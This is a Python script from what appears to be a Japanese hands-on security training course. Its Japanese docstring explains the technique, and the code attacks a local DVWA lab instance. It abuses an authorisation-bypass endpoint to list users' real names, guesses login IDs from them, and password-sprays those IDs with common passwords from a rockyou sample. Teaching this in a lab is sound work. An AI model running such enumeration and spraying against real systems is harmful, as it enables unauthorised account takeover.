"""
Stage 2: ユーザー名の洗い出し(Authorisation Bypass)+ Password Spraying デモ。

Stage 1 (brute_force.py) では、ターゲットのユーザーIDを `admin` に固定していました。
しかし実際には「ユーザーIDが `admin` である」ことすら、本来は攻撃者にはわからないはずです。

このDVWAには、Brute Forceとは別の脆弱性 (Authorisation Bypass) があります。
`vulnerabilities/authbypass/get_user_data.php` は、本来はadminだけが呼べるべき
「全ユーザーの氏名を返すAPI」ですが、Low/Mediumレベルでは権限チェックが無く、
ログインさえしていれば誰でも呼び出せてしまいます。

このスクリプトは:
  1. get_user_data.php を呼び出し、実在する利用者の「氏名」を手に入れる
  2. 氏名から、実務でありがちな命名規則(頭文字+苗字、ニックネームなど)で
     ログインIDの候補をいくつか推測する
  3. 推測したIDの候補 x 少数のよく使われるパスワードで、全アカウントに対して
     ログインを試す(1アカウントに大量のパスワードを試すのではなく、
     少数のパスワードを多数のアカウントに試す「Password Spraying」という手口)

実務でこれに近いことをする専用ツールに username-anarchy
(https://github.com/urbanadventurer/username-anarchy) があります。
実在の氏名から、大量のユーザー名候補パターンを自動生成してくれます。

このスクリプトの推測ロジックは単純なので、ニックネーム由来のIDなど、
命名規則から外れたアカウントは見つけられません。それこそが「なぜ実務では
これだけに頼らず、SQL Injectionのような別の手口も併用するのか」の理由です
(このハンズオンのPart 4で、まさにそれをやります)。

実行方法は handson/README.md を参照してください。
"""

import sys
import time
import urllib.error
from pathlib import Path

from dvwa_client import DvwaClient

BASE_URL = "http://host.docker.internal:4280"
DEFAULT_WORDLIST_PATH = Path(__file__).parent / "wordlists" / "rockyou-sample.txt"

# Spraying では「少数のパスワードを多数のアカウントに」試すのが定石。
# (1アカウントに大量のパスワードを試すとロックアウトや検知に引っかかりやすい)
SPRAY_PASSWORD_COUNT = 20


def load_wordlist(path):
    lines = Path(path).read_text(encoding="utf-8", errors="ignore").splitlines()
    return [line for line in lines if line and not line.startswith("#")]


def guess_usernames(first_name, surname):
    first = first_name.lower()
    last = surname.lower()
    return sorted(
        {
            first,
            last,
            first + last[:1],
            last[:1] + first,
            first[:1] + last,
            last + first[:1],
            f"{first}.{last}",
        }
    )


def main():
    wordlist_path = sys.argv[1] if len(sys.argv) > 1 else DEFAULT_WORDLIST_PATH
    spray_passwords = load_wordlist(wordlist_path)[:SPRAY_PASSWORD_COUNT]

    client = DvwaClient(BASE_URL)

    print("[*] admin/password でログインし、セッションを確立します...")
    client.login("admin", "password")
    client.set_security_level("low")

    print("[*] get_user_data.php を呼び出し、利用者の氏名を取得します")
    print("    (本来はadmin専用のはずが、Lowレベルでは誰でも呼び出せてしまう)...")
    users = client.get_user_directory()
    for u in users:
        print(f"    id={u['user_id']}: {u['first_name']} {u['surname']}")

    print(
        f"[*] 氏名からログインIDを推測し、上位{len(spray_passwords)}件のパスワードで"
        "スプレー攻撃(spray)を行います..."
    )
    found = []
    tried_usernames = set()
    start = time.monotonic()
    tries = 0
    for u in users:
        for candidate in guess_usernames(u["first_name"], u["surname"]):
            tried_usernames.add(candidate)
            for pw in spray_passwords:
                tries += 1
                if client.try_brute_login(candidate, pw):
                    print(f"[+] 発見: {candidate} / {pw}  (氏名: {u['first_name']} {u['surname']})")
                    found.append(candidate)
                    break
    elapsed = time.monotonic() - start

    print(f"\n[*] {tries}回の試行、{elapsed:.1f}秒で完了しました。")
    print(f"[*] {len(users)}アカウント中 {len(found)}アカウントに到達できました: {', '.join(found)}")
    print(
        "[*] 残りのアカウントは、単純な命名規則からの推測では見つけられませんでした"
        "(ニックネームやコードネームは推測できない、という現実的な限界です)。"
    )


if __name__ == "__main__":
    try:
        main()
    except urllib.error.URLError as exc:
        print(f"[!] DVWAに接続できませんでした: {exc}")
        print("    'docker compose up -d' でDVWAが起動しているか確認してください。")
